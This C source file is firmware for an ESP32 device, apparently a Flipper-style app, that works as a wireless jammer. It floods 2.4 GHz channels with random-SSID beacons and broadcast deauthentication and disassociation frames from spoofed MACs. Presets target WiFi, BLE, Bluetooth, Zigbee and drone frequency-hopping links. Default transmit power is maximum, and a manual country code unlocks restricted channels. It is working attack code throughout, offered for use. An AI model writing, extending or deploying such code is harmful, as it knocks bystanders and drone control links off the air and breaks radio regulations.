#include "wlan_jammer.h"

#include <string.h>

#include <esp_random.h>
#include <esp_timer.h>
#include <esp_wifi.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>

#include <furi.h>

#include "wlan_hal.h"

#define WJ_FRAME_MAX_LEN 192
#define WJ_S3_TASK_STACK 4096
#define WJ_S3_TASK_PRIO 5
/* Upper bound on how long a stop may block the caller (GUI thread). */
#define WJ_S3_STOP_WAIT_MS 500

#define WJ_FC_BEACON    0x0080
#define WJ_FC_DISASSOC  0x00A0
#define WJ_FC_DEAUTH    0x00C0
#define WJ_HDR_LEN      24
#define WJ_BEACON_FIXED 12

static const uint8_t wj_ch_2g[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13};
/* The channel row for the C5 source: 2.4 GHz first, then the 5 GHz UNII-1..3
 * set the external C5 hops. The S3 radio never leaves the 2.4 GHz row. */
static const uint8_t wj_ch_c5[] = {
    1,   2,   3,   4,   5,   6,   7,   8,   9,   10,  11,  12,  13,  36,
    40,  44,  48,  52,  56,  60,  64,  100, 104, 108, 112, 116, 120, 124,
    128, 132, 136, 140, 144, 149, 153, 157, 161, 165,
};

/*
 * All-band: 2402-2442 (ch1, secondary above) and 2442-2482 (ch9, secondary
 * below) are two legal HT40 pairings; together they tile the whole ISM band.
 * The shortest dwell makes this a fast wideband sweep, the closest an 802.11
 * radio gets to a single simultaneous wideband carrier.
 */
#define WJ_ALL_DWELL_MS 10
/* BLE advertising 37/38/39: 2402/2426/2480 -> primaries 1/5/13. */
static const uint8_t wj_ble_adv[] = {1, 5, 13};
#define WJ_BLE_ADV_DWELL_MS 400
#define WJ_BLE_DATA_DWELL_MS 10

/*
 * Per-target plan. dwell_ms == 0 takes the strategy's dwell. The S3 radio is
 * 2.4 GHz only; the C5 fields are the equivalent request for the optional
 * external radio (mode 5 = all-band frame-count sweep, 4 = BLE park on 1/6/13,
 * 3 = WIDE park on 1/6/11).
 */
typedef struct {
    const char* name;
    const char* short_name;
    uint16_t dwell_ms;
    bool random; /* FHSS target: next channel picked at random */
    uint8_t c5_band;
    uint8_t c5_mode;
} wj_target_desc_t;

static const wj_target_desc_t wj_targets[WJ_TARGET_COUNT] = {
    {"All (40M sweep)", "All", 0, false, WJ_C5_BAND_24, WJ_C5_MODE_ALLBAND},
    {"WiFi 2.4 GHz", "WiFi", 120, false, WJ_C5_BAND_24, WJ_C5_MODE_MIXED},
    {"BLE", "BLE", 0, false, WJ_C5_BAND_24, WJ_C5_MODE_BLE},
    {"BT Classic", "BT", 30, false, WJ_C5_BAND_24, WJ_C5_MODE_WIDE},
    {"Zigbee", "Zigbee", 50, false, WJ_C5_BAND_24, WJ_C5_MODE_MIXED},
    {"Drone FHSS", "Drone", 20, true, WJ_C5_BAND_24, WJ_C5_MODE_ALLBAND},
};

/* Per-strategy frame shape, dwell and frames per 1 ms tick. */
typedef struct {
    const char* name;
    uint8_t frame;
    uint16_t dwell_ms;
    uint8_t burst;
} wj_strategy_desc_t;

static const wj_strategy_desc_t wj_strategies[WJ_STRATEGY_COUNT] = {
    /* CW: an 802.11 radio cannot emit a true continuous carrier; a dense
     * beacon stream parked per channel is the nearest thing (the receiver's AGC
     * sees a permanently occupied channel). */
    {"CW", WJ_FRAME_BEACON, 300, 10},
    {"Flood", WJ_FRAME_MIXED, 120, 6},
    {"Turbo", WJ_FRAME_DEAUTH, 30, 12},
    {"AFH", WJ_FRAME_DEAUTH, 500, 4},
};

#define WJ_PLAN_MAX 20

/* TX power in 0.25 dBm units: 2 / 7 / 13 / 20 dBm. */
static const uint8_t wj_pa_units[WJ_PA_COUNT] = {8, 28, 52, 80};

typedef struct {
    uint8_t primary;
    wifi_second_chan_t second;
    uint16_t dwell_ms;
} wj_step_t;

static const wj_target_desc_t* wj_target(uint8_t target) {
    return &wj_targets[target % WJ_TARGET_COUNT];
}

static const wj_strategy_desc_t* wj_strategy(uint8_t strategy) {
    return &wj_strategies[strategy % WJ_STRATEGY_COUNT];
}

/* Builds the visit plan for one target. fixed != 0 parks on that channel. */
static size_t wj_build_plan(uint8_t target, uint8_t fixed, uint16_t dwell_ms, wj_step_t* plan) {
    size_t n = 0;

    if(fixed) {
        plan[n].primary = fixed;
        plan[n].second = WIFI_SECOND_CHAN_NONE;
        plan[n].dwell_ms = dwell_ms;
        return 1;
    }

    if(target == WJ_TARGET_ALL) {
        plan[n].primary = 1;
        plan[n].second = WIFI_SECOND_CHAN_ABOVE;
        plan[n].dwell_ms = WJ_ALL_DWELL_MS;
        n++;
        plan[n].primary = 9;
        plan[n].second = WIFI_SECOND_CHAN_BELOW;
        plan[n].dwell_ms = WJ_ALL_DWELL_MS;
        n++;
        return n;
    }

    if(target == WJ_TARGET_BLE) {
        for(size_t i = 0; i < sizeof(wj_ble_adv); i++) {
            plan[n].primary = wj_ble_adv[i];
            plan[n].second = WIFI_SECOND_CHAN_NONE;
            plan[n].dwell_ms = WJ_BLE_ADV_DWELL_MS;
            n++;
        }
        for(size_t i = 0; i < sizeof(wj_ch_2g) && n < WJ_PLAN_MAX; i++) {
            plan[n].primary = wj_ch_2g[i];
            plan[n].second = WIFI_SECOND_CHAN_NONE;
            plan[n].dwell_ms = WJ_BLE_DATA_DWELL_MS;
            n++;
        }
        return n;
    }

    for(size_t i = 0; i < sizeof(wj_ch_2g) && n < WJ_PLAN_MAX; i++) {
        plan[n].primary = wj_ch_2g[i];
        plan[n].second = WIFI_SECOND_CHAN_NONE;
        plan[n].dwell_ms = dwell_ms;
        n++;
    }
    return n;
}

/* ------------------------------------------------------------------------- */
/* Local S3 radio                                                            */
/* ------------------------------------------------------------------------- */

static TaskHandle_t s_s3_task = NULL;
static volatile bool s_s3_run = false;
static volatile uint32_t s_s3_frames = 0;
static volatile uint32_t s_s3_deauths = 0;
static volatile uint8_t s_s3_err = 0;
static volatile uint8_t s_s3_live_channel = 0;

static uint8_t s_s3_target = WJ_TARGET_WIFI;
static uint8_t s_s3_frame = WJ_FRAME_MIXED;
static uint8_t s_s3_burst = 6;
static uint16_t s_s3_dwell_ms = WJ_HOP_MS;
static bool s_s3_wide = false;
static uint8_t s_s3_fixed_channel = 0;

static void put_le16(uint8_t* p, uint16_t v) {
    p[0] = (uint8_t)(v & 0xFF);
    p[1] = (uint8_t)(v >> 8);
}

static void put_seq(uint8_t* buf, uint32_t seq) {
    put_le16(buf + 22, (uint16_t)((seq & 0x0FFF) << 4));
}

/* Locally administered unicast MAC: no real vendor OUI is ever claimed. */
static void random_mac(uint8_t* mac) {
    esp_fill_random(mac, 6);
    mac[0] = (uint8_t)((mac[0] | 0x02) & 0xFE);
}

static int frame_beacon(uint8_t* buf, size_t cap, uint8_t channel, uint32_t seq) {
    static const uint8_t rates[8] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
    static const char charset[] =
        "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_.";
    const size_t fixed_end = WJ_HDR_LEN + WJ_BEACON_FIXED;

    if(cap < fixed_end + 2 + 20 + 10 + 3) return -1;
    memset(buf, 0, fixed_end);

    put_le16(buf, WJ_FC_BEACON);
    memset(buf + 4, 0xFF, 6);
    random_mac(buf + 10);
    memcpy(buf + 16, buf + 10, 6);
    put_seq(buf, seq);

    buf[32] = 100; /* beacon interval, TU */
    buf[33] = 0;
    put_le16(buf + 34, 0x0401); /* ESS + short slot time */

    size_t off = fixed_end;
    uint32_t ssid_len = 1 + (esp_random() % 20);
    buf[off++] = 0;
    buf[off++] = (uint8_t)ssid_len;
    for(uint32_t i = 0; i < ssid_len; i++) {
        buf[off++] = (uint8_t)charset[esp_random() % (sizeof(charset) - 1)];
    }

    buf[off++] = 1;
    buf[off++] = 8;
    memcpy(buf + off, rates, sizeof(rates));
    off += sizeof(rates);

    buf[off++] = 3;
    buf[off++] = 1;
    buf[off++] = channel;

    return (int)off;
}

static int frame_mgmt(uint8_t* buf, size_t cap, uint16_t fc, uint8_t reason, uint32_t seq) {
    if(cap < WJ_HDR_LEN + 2) return -1;
    memset(buf, 0, WJ_HDR_LEN + 2);
    put_le16(buf, fc);
    memset(buf + 4, 0xFF, 6); /* broadcast destination: every client in range */
    random_mac(buf + 10);
    memcpy(buf + 16, buf + 10, 6);
    put_seq(buf, seq);
    buf[24] = reason;
    buf[25] = 0;
    return WJ_HDR_LEN + 2;
}

static void blast(uint8_t frame_mode, uint8_t channel, uint32_t* seq, uint8_t* frame) {
    int len;

    if(frame_mode != WJ_FRAME_DEAUTH) {
        len = frame_beacon(frame, WJ_FRAME_MAX_LEN, channel, (*seq)++);
        if(len > 0 && esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK) {
            s_s3_frames++;
        }
    }

    if(frame_mode != WJ_FRAME_BEACON) {
        len = frame_mgmt(frame, WJ_FRAME_MAX_LEN, WJ_FC_DEAUTH, 0x07, (*seq)++);
        if(len > 0 && esp_wifi_80211_tx(WIFI_IF_STA, frame, len, true) == ESP_OK) {
            s_s3_frames++;
            s_s3_deauths++;
        }

        len = frame_mgmt(frame, WJ_FRAME_MAX_LEN, WJ_FC_DISASSOC, 0x08, (*seq)++);
        if(len > 0 && esp_wifi_80211_tx(WIFI_IF_STA, frame, len, true) == ESP_OK) {
            s_s3_frames++;
            s_s3_deauths++;
        }
    }
}

/*
 * Channels 12/13 are refused with the default (US) driver country, which also
 * silently rejects set_channel(12/13). A manual country with nchan 13 unlocks
 * them; if the driver refuses that, fall back to 1..11.
 */
static void apply_country(void) {
    wifi_country_t country = {
        .cc = "01",
        .schan = 1,
        .nchan = 13,
        .max_tx_power = 80,
        .policy = WIFI_COUNTRY_POLICY_MANUAL,
    };
    if(esp_wifi_set_country(&country) != ESP_OK) {
        country.nchan = 11;
        if(esp_wifi_set_country(&country) != ESP_OK) s_s3_err = 7;
    }
}

/* Same shape as the SSID-spam task in wlan_hal: own task, self-delete, the
 * starter waits on the handle before returning from stop. */
static void jammer_s3_task(void* arg) {
    UNUSED(arg);

    uint8_t frame[WJ_FRAME_MAX_LEN];
    uint32_t seq = 0;
    size_t idx = 0;

    /* Promiscuous on keeps the radio awake and lets 80211_tx run on STA. */
    if(esp_wifi_set_promiscuous(true) != ESP_OK) {
        s_s3_err = 1;
        s_s3_run = false;
    }

    if(esp_wifi_set_bandwidth(WIFI_IF_STA, s_s3_wide ? WIFI_BW_HT40 : WIFI_BW_HT20) != ESP_OK) {
        s_s3_err = 5;
    }

    /* DSSS 11b gives a ~22 MHz main lobe: one carrier cuts the channels on
     * either side of it, the widest footprint the S3 can put on one channel.
     * The HT40 targets keep 11n and take their width from the bandwidth. */
    const uint8_t protocol = s_s3_wide ? (WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N) :
                                        WIFI_PROTOCOL_11B;
    if(esp_wifi_set_protocol(WIFI_IF_STA, protocol) != ESP_OK) {
        s_s3_err = 9;
    }

    wj_step_t plan[WJ_PLAN_MAX];
    const size_t nplan =
        wj_build_plan(s_s3_target, s_s3_fixed_channel, s_s3_dwell_ms, plan);

    const bool random_hop = wj_targets[s_s3_target].random;

    while(s_s3_run && nplan > 0) {
        size_t step;
        if(random_hop) {
            step = esp_random() % nplan;
        } else {
            step = idx % nplan;
            idx++;
        }
        const wj_step_t* st = &plan[step];

        if(esp_wifi_set_channel(st->primary, st->second) != ESP_OK) {
            /* Some secondary placements may be refused by the driver; fall
               back to the primary alone rather than stall. */
            if(esp_wifi_set_channel(st->primary, WIFI_SECOND_CHAN_NONE) != ESP_OK) {
                s_s3_err = 2;
            }
        }
        s_s3_live_channel = st->primary;

        const int64_t deadline = esp_timer_get_time() + (int64_t)st->dwell_ms * 1000;
        do {
            for(int i = 0; i < s_s3_burst && s_s3_run; i++) {
                blast(s_s3_frame, st->primary, &seq, frame);
            }
            vTaskDelay(1); /* yield to the GUI and IDLE every burst */
        } while(s_s3_run && esp_timer_get_time() < deadline);
    }

    esp_wifi_set_promiscuous(false);
    s_s3_task = NULL;
    vTaskDelete(NULL);
}

static bool jammer_s3_start(WlanJammer* jam) {
    if(s_s3_task) return false;

    if(!wlan_hal_is_started()) {
        if(!wlan_hal_start()) {
            s_s3_err = 3;
            return false;
        }
    }
    if(wlan_hal_is_connected()) wlan_hal_disconnect();

    const wj_target_desc_t* t = wj_target(jam->target);
    const wj_strategy_desc_t* s = wj_strategy(jam->strategy);

    s_s3_target = jam->target;
    s_s3_frame = s->frame;
    s_s3_burst = s->burst;
    s_s3_dwell_ms = t->dwell_ms ? t->dwell_ms : s->dwell_ms;
    /* HT40 for the two wide carriers of All, and for BLE advertising. */
    s_s3_wide = (jam->target == WJ_TARGET_ALL || jam->target == WJ_TARGET_BLE);
    s_s3_fixed_channel = (jam->channel > 0 && jam->channel <= 13) ? jam->channel : 0;
    s_s3_frames = 0;
    s_s3_deauths = 0;
    s_s3_err = 0;
    s_s3_live_channel = jam->channel;

    apply_country();

    /* Live TX power: the PA ceiling of the S3 radio. A refusal leaves the
     * driver's default in place and is reported on the run screen. */
    if(esp_wifi_set_max_tx_power(wj_pa_units[jam->pa % WJ_PA_COUNT]) != ESP_OK) {
        s_s3_err = 8;
    }

    s_s3_run = true;
    if(xTaskCreate(jammer_s3_task, "JammerS3", WJ_S3_TASK_STACK, NULL, WJ_S3_TASK_PRIO,
                    &s_s3_task) != pdPASS) {
        s_s3_run = false;
        s_s3_task = NULL;
        s_s3_err = 4;
        return false;
    }
    return true;
}

static void jammer_s3_stop(void) {
    if(!s_s3_run && !s_s3_task) return;
    s_s3_run = false;

    /* Task deletes itself; wait for the handle to clear. Bounded because this
     * runs on the GUI thread: a driver that stops answering esp_wifi_80211_tx
     * would otherwise freeze the UI here with no way out. The handle stays set
     * on a timeout, so the next start reports "S3 radio busy" instead of
     * spawning a second task onto the same radio. */
    for(int i = 0; i < WJ_S3_STOP_WAIT_MS / 10 && s_s3_task; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if(s_s3_task) s_s3_err = 6;
}

/* ------------------------------------------------------------------------- */
/* ESP32-C5 over the Grove link (optional, 2.4 + 5 GHz)                      */
/* ------------------------------------------------------------------------- */

static void c5_sync_config(const WlanJammer* jam) {
    const wj_target_desc_t* t = wj_target(jam->target);

    wj_c5_write(WJ_C5_REG_BAND, (jam->band == WJ_BAND_5G) ? WJ_C5_BAND_5G : t->c5_band);
    wj_c5_write(WJ_C5_REG_MODE, t->c5_mode);
    wj_c5_write(WJ_C5_REG_CHANNEL, jam->channel);
    wj_c5_write(WJ_C5_REG_HOP, WJ_HOP_UNITS);
}

static void jammer_defaults(WlanJammer* jam) {
    if(jam->initialised) return;
    jam->initialised = true;
    /* The S3 is the primary source: the C5 is only an optional extra. */
    jam->source = WJ_SRC_S3;
    jam->target = WJ_TARGET_WIFI;
    jam->strategy = WJ_STRATEGY_TURBO;
    jam->pa = WJ_PA_MAX;
    jam->band = WJ_BAND_24;
    jam->channel = 0;
}

/* ------------------------------------------------------------------------- */
/* Engine                                                                    */
/* ------------------------------------------------------------------------- */

void wlan_jammer_detect(WlanJammer* jam) {
    if(!jam) return;
    jammer_defaults(jam);

    uint8_t map[WJ_C5_REG_COUNT];
    bool present = wj_c5_read(map) && map[WJ_C5_REG_VERSION] == WJ_C5_VERSION;

    jam->c5_info.bus_ok = wj_c5_init();
    jam->c5_info.present = present;
    if(present) {
        jam->c5_info.version = map[WJ_C5_REG_VERSION];
        jam->c5_present = true;
        jam->c5_version = map[WJ_C5_REG_VERSION];
    } else {
        jam->c5_present = false;
        jam->c5_version = 0;
        /* The C5 cannot stay selected; the S3 keeps working on its own. */
        if(jam->source == WJ_SRC_C5) {
            if(jam->running) wlan_jammer_stop(jam);
            jam->source = WJ_SRC_S3;
            jam->band = WJ_BAND_24;
            jam->channel = 0;
        }
    }
}

void wlan_jammer_scan(WlanJammer* jam) {
    if(!jam) return;
    jammer_defaults(jam);

    WlanJammerC5Info info;
    wj_c5_probe(&info);
    jam->c5_info = info;
    jam->c5_present = info.present;
    jam->c5_version = info.present ? info.version : 0;

    if(!info.present && jam->source == WJ_SRC_C5) {
        if(jam->running) wlan_jammer_stop(jam);
        jam->source = WJ_SRC_S3;
        jam->band = WJ_BAND_24;
        jam->channel = 0;
    }
}

bool wlan_jammer_start(WlanJammer* jam) {
    if(!jam) return false;

    jam->frames = 0;
    jam->deauths = 0;
    jam->c5_state = 0;
    jam->c5_error = 0;

    if(jam->source == WJ_SRC_S3) {
        jam->band = WJ_BAND_24; /* no 5 GHz front end on the S3 */
        if(!jammer_s3_start(jam)) return false;
        jam->running = true;
        return true;
    }

    if(!jam->c5_present) return false;

    c5_sync_config(jam);
    if(!wj_c5_write(WJ_C5_REG_CMD, 1)) {
        jam->c5_present = false;
        return false;
    }
    jam->running = true;
    return true;
}

void wlan_jammer_stop(WlanJammer* jam) {
    if(!jam) return;

    if(jam->source == WJ_SRC_S3) {
        jammer_s3_stop();
    } else if(jam->c5_present) {
        wj_c5_write(WJ_C5_REG_CMD, 2);
    }
    jam->running = false;
}

void wlan_jammer_poll(WlanJammer* jam) {
    if(!jam) return;

    if(jam->source == WJ_SRC_S3) {
        jam->frames = s_s3_frames;
        jam->deauths = s_s3_deauths;
        jam->live_channel = s_s3_live_channel;
        jam->live_band = WJ_BAND_24;
        jam->c5_error = s_s3_err;
        if(jam->running && !s_s3_run) jam->running = false; /* task bailed */
        return;
    }

    uint8_t map[WJ_C5_REG_COUNT];
    if(!wj_c5_read(map)) {
        jam->c5_present = false;
        jam->running = false;
        /* The C5 is optional: drop back to the S3 and keep the app usable. */
        jam->source = WJ_SRC_S3;
        jam->band = WJ_BAND_24;
        jam->channel = 0;
        return;
    }

    jam->c5_info.present = true;
    jam->c5_state = map[WJ_C5_REG_CMD];
    jam->frames = (uint32_t)map[WJ_C5_REG_FRAMES] |
                  ((uint32_t)map[WJ_C5_REG_FRAMES + 1] << 8) |
                  ((uint32_t)map[WJ_C5_REG_FRAMES + 2] << 16) |
                  ((uint32_t)map[WJ_C5_REG_FRAMES + 3] << 24);
    jam->deauths = (uint32_t)map[WJ_C5_REG_DEAUTHS] |
                   ((uint32_t)map[WJ_C5_REG_DEAUTHS + 1] << 8);
    jam->live_channel = map[WJ_C5_REG_LIVE_CH];
    jam->live_band = map[WJ_C5_REG_LIVE_BAND];
    jam->c5_error = map[WJ_C5_REG_ERROR];
    jam->running = (map[WJ_C5_REG_CMD] == 1);
}

const char* wlan_jammer_target_name(uint8_t target) {
    return wj_target(target)->name;
}

const char* wlan_jammer_target_short(uint8_t target) {
    return wj_target(target)->short_name;
}

const char* wlan_jammer_strategy_name(uint8_t strategy) {
    return wj_strategy(strategy)->name;
}

const char* wlan_jammer_frame_name(uint8_t frame) {
    switch(frame) {
    case WJ_FRAME_BEACON:
        return "BEACON";
    case WJ_FRAME_DEAUTH:
        return "DEAUTH";
    default:
        return "MIXED";
    }
}

const char* wlan_jammer_pa_name(uint8_t pa) {
    switch(pa) {
    case WJ_PA_MIN:
        return "MIN";
    case WJ_PA_LOW:
        return "LOW";
    case WJ_PA_HIGH:
        return "HIGH";
    default:
        return "MAX";
    }
}

uint8_t wlan_jammer_channel_band(uint8_t channel) {
    return (channel >= 36) ? WJ_BAND_5G : WJ_BAND_24;
}

uint8_t wlan_jammer_next_channel(uint8_t source, uint8_t current) {
    const uint8_t* list = (source == WJ_SRC_C5) ? wj_ch_c5 : wj_ch_2g;
    const size_t count = (source == WJ_SRC_C5) ?
                             sizeof(wj_ch_c5) / sizeof(wj_ch_c5[0]) :
                             sizeof(wj_ch_2g) / sizeof(wj_ch_2g[0]);

    if(current == 0) return list[0];
    for(size_t i = 0; i < count; i++) {
        if(list[i] == current) {
            return (i + 1 < count) ? list[i + 1] : 0; /* wraps back to HOP */
        }
    }
    return 0;
}
